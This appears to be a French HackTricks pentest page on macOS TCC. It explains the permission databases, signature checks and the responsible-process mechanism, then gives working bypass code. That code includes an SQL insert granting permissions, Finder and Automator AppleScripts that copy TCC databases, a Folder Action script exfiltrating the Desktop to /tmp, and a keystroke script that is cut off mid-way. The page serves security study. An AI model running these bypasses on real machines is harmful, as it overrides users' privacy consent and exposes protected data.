# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Informations de base**

**TCC (Transparency, Consent, and Control)** est un protocole de sécurité qui régit les autorisations des applications. Son rôle principal est de protéger les fonctionnalités sensibles telles que **les services de localisation, les contacts, les photos, le microphone, la caméra, l’accessibilité et l’accès complet au disque**. En exigeant le consentement explicite de l’utilisateur avant d’autoriser une application à accéder à ces éléments, TCC renforce la confidentialité et le contrôle des utilisateurs sur leurs données.

Les utilisateurs rencontrent TCC lorsque des applications demandent l’accès à des fonctionnalités protégées. Une invite leur permet alors **d’autoriser ou de refuser l’accès**. TCC prend également en compte les actions directes de l’utilisateur, telles que **le glisser-déposer de fichiers dans une application**, pour accorder l’accès à des fichiers précis. Ainsi, les applications n’accèdent qu’à ce qui a été explicitement autorisé.

![Exemple d’invite TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** est géré par le **démon** situé dans `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` et configuré dans `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (qui enregistre le service Mach `com.apple.tccd.system`).

Un **tccd en mode utilisateur** s’exécute pour chaque utilisateur connecté. Il est défini dans `/System/Library/LaunchAgents/com.apple.tccd.plist` et enregistre les services Mach `com.apple.tccd` et `com.apple.usernotifications.delegate.com.apple.tccd`.

Vous pouvez voir ici tccd s’exécuter à la fois en tant que système et en tant qu’utilisateur :

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Les autorisations sont **héritées de l’application parente** et les **autorisations** sont **suivies** en fonction du **Bundle ID** et du **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Bases de données TCC

Les autorisations et les refus sont ensuite stockés dans plusieurs bases de données TCC :

- La base de données à l’échelle du système dans **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Cette base de données est **protégée par SIP** ; seul un contournement de SIP permet donc d’y écrire.
- La base de données TCC de l’utilisateur **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**, pour les préférences propres à chaque utilisateur.
  - Cette base de données est protégée : seuls les processus disposant de privilèges TCC élevés, comme l’accès complet au disque, peuvent y écrire (mais elle n’est pas protégée par SIP).

> [!WARNING]
> Les bases de données précédentes sont également **protégées par TCC contre les accès en lecture**. Vous **ne pourrez donc pas lire** la base de données TCC de votre utilisateur habituel, sauf depuis un processus disposant de privilèges TCC.
>
> Toutefois, n’oubliez pas qu’un processus disposant de ces privilèges élevés (comme **FDA** ou **`kTCCServiceEndpointSecurityClient`**) pourra écrire dans la base de données TCC des utilisateurs.

- Il existe une **troisième** base de données TCC dans **`/var/db/locationd/clients.plist`** qui indique les clients autorisés à **accéder aux services de localisation**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** enregistre les chemins des bases de données TCC enregistrées. Une base de données utilisateur implantée peut être rejetée si elle n’est pas enregistrée ; connaître ce chemin ne donne pas, à lui seul, accès à l’une ou l’autre des bases de données.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** contient les décisions gérées de contrôle des politiques de préférences de confidentialité (PPPC). Consultez-le lorsqu’une application dispose d’une autorisation gérée absente des lignes `access` ordinaires.<sup>[[7]](#references)</sup>
- Le fichier **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**, protégé par SIP (mais lisible par tout le monde), est une liste d’autorisation des applications qui nécessitent une exception TCC.

> [!TIP]
> La base de données TCC sur **iOS** se trouve dans **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> L’**interface du centre de notifications** peut apporter des **modifications à la base de données TCC du système** :
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Cependant, les utilisateurs peuvent **réinitialiser les règles** à l’aide de l’utilitaire de ligne de commande **`tccutil`** ; celui-ci ne dispose d’aucune opération de requête documentée.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Interroger les bases de données

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> En consultant les deux bases de données, vous pouvez vérifier les autorisations qu’une application possède, celles qui lui ont été refusées ou celles qu’elle n’a pas encore demandées (elle les demandera).

- **`service`** est la représentation sous forme de chaîne de l’**autorisation** TCC
- **`client`** est l’**identifiant de bundle** ou le **chemin vers le binaire** auquel s’appliquent les autorisations
- **`client_type`** indique s’il s’agit d’un identifiant de bundle (0) ou d’un chemin absolu (1)

<details>

<summary>Comment l’exécuter s’il s’agit d’un chemin absolu</summary>

Exécutez simplement **`launctl load you_bin.plist`**, avec un fichier plist comme celui-ci :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- Le champ **`auth_value`** peut prendre différentes valeurs : denied(0), unknown(1), allowed(2) ou limited(3).
- Le champ **`auth_reason`** peut prendre les valeurs suivantes : Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Le champ **csreq** indique comment vérifier le binaire à exécuter et lui accorder les autorisations TCC :

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Pour plus d'informations sur les **autres champs** du tableau, [**consultez cet article de blog**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Vous pouvez également vérifier les **autorisations déjà accordées** aux applications dans `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Les utilisateurs peuvent **réinitialiser** les règles à l'aide de **`tccutil`**, mais doivent examiner les bases de données pour consulter les autorisations accordées.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Réinitialiser les autorisations TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Identifier les autorisations accordées entre émetteurs et cibles pour Apple Events

Une autorisation Automation est une décision **d’un émetteur vers une cible**, et non une permission de contrôler toutes les applications. Si vous avez accès à la base de données de l’utilisateur, recensez les paires émetteur/cible autorisées avant d’essayer les procédures [Apple Events](macos-apple-events.md) ou Finder ci-dessous. `csreq` identifie l’émetteur et `indirect_object_code_identity` identifie la cible ; décodez chaque blob non nul à l’aide de la méthode `csreq` décrite plus haut.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Vérifications des signatures par TCC

La **base de données** TCC stocke le **Bundle ID** de l’application, mais elle **stocke** également des **informations** sur sa **signature** pour **s’assurer** que l’application qui demande à utiliser une autorisation est bien la bonne.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Par conséquent, les autres applications utilisant le même nom et le même identifiant de bundle ne pourront pas accéder aux autorisations accordées à d’autres applications.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements et autorisations TCC

Une autorisation TCC ne lève pas les restrictions de l’**App Sandbox**. Un client caméra exécuté dans une sandbox a besoin de `com.apple.security.device.camera` ; Apple propose également cette capacité aux applications utilisant le Hardened Runtime. Aucun de ces entitlements ne contourne la demande distincte de consentement de l’utilisateur. Ne considérez pas l’entitlement de sandbox comme un prérequis absolu pour tous les processus qui ne s’exécutent pas dans une sandbox. Lorsqu’une requête échoue, vérifiez à la fois les entitlements de l’exécutable et l’application responsable.<sup>[[8]](#references)[[9]](#references)</sup>

Notez que les entitlements sont des fichiers plist et font partie de la signature de code. Ils sont également hachés dans cette signature au moyen de slots spéciaux et peuvent être interrogés soit dans le noyau par du code du noyau, soit par du code en espace utilisateur à l’aide de `csops(#169)` ou de `csops_audittoken(#170)`.

Cependant, pour **accéder** à **certains dossiers de l’utilisateur**, tels que `~/Desktop`, `~/Downloads` et `~/Documents`, les applications **n’ont pas besoin** d’**entitlements** particuliers. Le système gère l’accès de manière transparente et **demande l’autorisation de l’utilisateur** si nécessaire.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Les applications d’Apple **ne déclenchent pas de demandes d’autorisation**. Elles disposent de **droits préaccordés** dans leur liste d’**entitlements**, ce qui signifie qu’elles **ne déclenchent jamais de fenêtre contextuelle** et qu’elles **n’apparaissent pas non plus** dans les **bases de données TCC.** Par exemple :

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Cela évitera que Calendrier demande à l’utilisateur l’accès aux rappels, au calendrier et au carnet d’adresses.

> [!TIP]
> Outre la documentation officielle sur les entitlements, il est également possible de trouver des **informations intéressantes sur les entitlements sur** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Parmi les permissions TCC figurent kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Il n’existe aucune liste publique qui les recense toutes, mais vous pouvez consulter cette [**liste des permissions connues**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Emplacements sensibles non protégés

- $HOME (lui-même)
- $HOME/.ssh, $HOME/.aws, etc
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Intention de l’utilisateur / com.apple.macl

Comme indiqué précédemment, il est possible d’**accorder à une application l’accès à un fichier en le faisant glisser\&déposer sur celle-ci**. Cet accès ne sera indiqué dans aucune base de données TCC, mais figurera sous forme d’**attribut étendu** **du fichier**. Cet attribut **stockera l’UUID** de l’application autorisée :<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Il est curieux que l’attribut **`com.apple.macl`** soit géré par la **Sandbox**, et non par tccd.
>
> Notez également que, si vous déplacez vers un autre ordinateur un fichier qui autorise l’UUID d’une application sur votre ordinateur, cette autorisation ne donnera pas accès à l’application, car une même application aura des UID différents.

L’attribut étendu `com.apple.macl` **ne peut pas être supprimé** comme les autres attributs étendus, car il est **protégé par SIP**. Toutefois, comme [**expliqué dans cet article**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), il est possible de le désactiver en **compressant** le fichier au format ZIP, en le **supprimant**, puis en le **décompressant**.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Mécanisme de processus responsable de XNU

Dans macOS/iOS, le mécanisme de **processus responsable** est une fonctionnalité de sécurité essentielle utilisée par le framework **TCC (Transparency, Consent, and Control)** et d’autres systèmes de sécurité pour déterminer quel processus est, en définitive, responsable d’une action, même lorsque celle-ci passe par une chaîne de processus enfants.

Lorsque TCC vérifie les autorisations (par exemple, pour la caméra, le microphone ou la localisation), il ne vérifie pas toujours le processus immédiat qui effectue la demande. Il vérifie plutôt le **processus responsable** — généralement l’application graphique qui a lancé l’action, même si la demande provient en réalité d’un processus auxiliaire ou d’un daemon.

Pour identifier l’application à laquelle une demande est effectivement attribuée, affichez en continu les messages `AttributionChain` de TCC pendant que vous déclenchez l’opération protégée. Cette méthode est plus fiable que d’accorder une autorisation à l’exécutable auxiliaire au seul motif qu’il a effectué l’appel API. Comparez l’identité indiquée avec l’identifiant du bundle ou le chemin et l’exigence de signature figurant dans la ligne `access` correspondante.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Comment le processus responsable est défini</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Champs de la structure du processus

Chaque processus dans XNU conserve deux identifiants UUID essentiels :

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`** : L’UUID propre au processus (issu de la commande de chargement `LC_UUID` de son binaire Mach-O)
- **`p_responsible_pid`** : Le PID du processus responsable
- **`p_responsible_uuid`** : L’UUID du processus responsable (persiste même après la fin de ce processus)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Comment le processus responsable est défini

1. **Lors de la création du processus (Fork)**

Lorsqu’un nouveau processus est créé au moyen de `fork()` ou de `posix_spawn()`, le processus responsable est hérité du parent (l’appel système `exec()` réutilise la structure `proc` existante, cette étape n’y est donc pas répétée) :

**Emplacement** : `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Points clés :**
- Les processus enfants **héritent** du `p_responsible_pid` du parent
- Cela crée une **chaîne de responsabilité** dans la hiérarchie des processus
- Le processus responsable renvoie généralement à l’application graphique d’origine

2. **La fonction centrale : `proc_set_responsible_pid()`**

**Emplacement** : `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Ce que fait cette fonction :**
1. **Définit le PID responsable** dans le processus cible
2. **Recherche le processus responsable** à l’aide de `proc_find()` (incrémente le compteur de références)
3. **Copie l’UUID** depuis le `p_uuid` du processus responsable vers le `p_responsible_uuid` du processus cible
4. **Libère la référence** avec `proc_rele()` (décrémente le compteur de références)

3. **Pourquoi stocker à la fois le PID et l’UUID ?**

Le stockage des deux résout un problème critique :

| Champ | Rôle | Problème | Solution |
|-------|---------|---------|----------|
| `p_responsible_pid` | Recherche rapide du processus actuel | Le PID peut être réutilisé après la fin du processus | Utilisé pour rechercher le processus actif |
| `p_responsible_uuid` | Identification persistante | Reste valable après la fin du processus | Utilisé pour les contrôles de sécurité et les audits |

**Le problème** : si le processus responsable se termine avant le processus enfant, son PID peut être réutilisé et attribué à un processus complètement différent.

**La solution** : l’UUID est immuable et identifie de manière unique le binaire précis qui était responsable, même après la fin de son exécution.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Déroulement de la création d’un processus

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Source de l’UUID : commande de chargement LC_UUID

L’UUID stocké dans `p_uuid` provient de la **commande de chargement `LC_UUID` de l’exécutable Mach-O** :

1. **Au moment de la compilation**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Temps d’exécution**

**Emplacement** : `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Stocké dans la structure du processus**

**Emplacement** : `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Emplacement** : `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Élévation de privilèges et contournements de TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Insertion dans TCC

Si, à un moment donné, vous parvenez à obtenir un accès en écriture à une base de données TCC, vous pouvez utiliser une commande comme la suivante pour ajouter une entrée (supprimez les commentaires) :

<details>

<summary>Exemple d'insertion dans TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Charges utiles TCC

Si vous avez réussi à accéder à une application disposant de certaines autorisations TCC, consultez la page suivante, qui présente des charges utiles TCC permettant d’en abuser :


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Pour en savoir plus sur les Apple Events, consultez :


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>De l’automatisation (Finder) à la FDA\*

Le nom TCC de l’autorisation d’automatisation est : **`kTCCServiceAppleEvents`**\
Cette autorisation TCC précise également **l’application qui peut être contrôlée** dans la base de données TCC (elle ne permet donc pas de tout contrôler).

**Finder** est une application qui **dispose toujours de la FDA** (même si cela n’apparaît pas dans l’interface utilisateur). Si vous disposez de privilèges d’**automatisation** sur Finder, vous pouvez exploiter ses privilèges pour **lui faire effectuer certaines actions**.\
Dans ce cas, votre application aurait besoin de l’autorisation **`kTCCServiceAppleEvents`** sur **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Une variante d’écriture signalée, lorsqu’un accès à Finder via Automation est disponible, consiste à demander à Finder de **renommer le répertoire utilisateur `com.apple.TCC`**. La base de données située sous le chemin renommé était ensuite copiée dans un répertoire de préparation, modifiée à cet endroit, recopiée à son emplacement d’origine, puis le nom du répertoire était rétabli. La nouvelle ligne `kTCCServiceAppleEvents` doit identifier **à la fois** le binaire émetteur et Finder, y compris leurs exigences en matière de code ; accorder une autorisation à un émetteur sans l’identité de la cible n’est pas équivalent. Cette technique dépend du chemin : vérifiez-la donc sur la version de macOS ciblée plutôt que de supposer que l’accès à Finder via Automation permet à lui seul d’écrire librement dans la base de données.<sup>[[11]](#references)</sup>

> [!WARNING]
> Avec cette autorisation, vous pourrez **demander à Finder d’accéder aux dossiers soumis aux restrictions TCC** et de vous fournir les fichiers, mais, à ma connaissance, vous **ne pourrez pas faire exécuter du code arbitraire par Finder** pour exploiter pleinement son accès FDA.
>
> Vous ne pourrez donc pas exploiter toutes les capacités offertes par FDA.

Voici la demande d’autorisation TCC permettant d’obtenir les privilèges Automation sur Finder :

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Notez que, comme l’application **Automator** dispose de l’autorisation TCC **`kTCCServiceAppleEvents`**, elle peut **contrôler n’importe quelle application**, comme Finder. Si vous avez l’autorisation de contrôler Automator, vous pouvez donc aussi contrôler **Finder** avec un code comme celui ci-dessous :

<details>

<summary>Obtenir un shell dans Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Il en va de même avec **l’app Script Editor,** qui peut contrôler Finder, mais il est impossible de la forcer à exécuter un script à l’aide d’un AppleScript.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>De l’automatisation (SE) vers certains dossiers protégés par TCC

**System Events peut créer des Folder Actions, et les Folder Actions peuvent accéder à certains dossiers protégés par TCC** (Desktop, Documents et Downloads) ; un script comme le suivant peut donc être utilisé pour exploiter ce comportement :

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automation (SE) + Accessibilité pour FDA

Automation sur **`System Events`** + Accessibilité (à l’aide de `kTCCServicePostEvent` et `kTCCServiceAccessibility`) permet d’**envoyer des frappes clavier aux processus**. Vous pourriez ainsi utiliser Finder pour modifier le fichier TCC.db de l’utilisateur ou accorder FDA à une application arbitraire (bien qu’un mot de passe puisse être demandé pour cela).

Exemple d’écrasement du fichier TCC.db de l’utilisateur avec Finder :

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
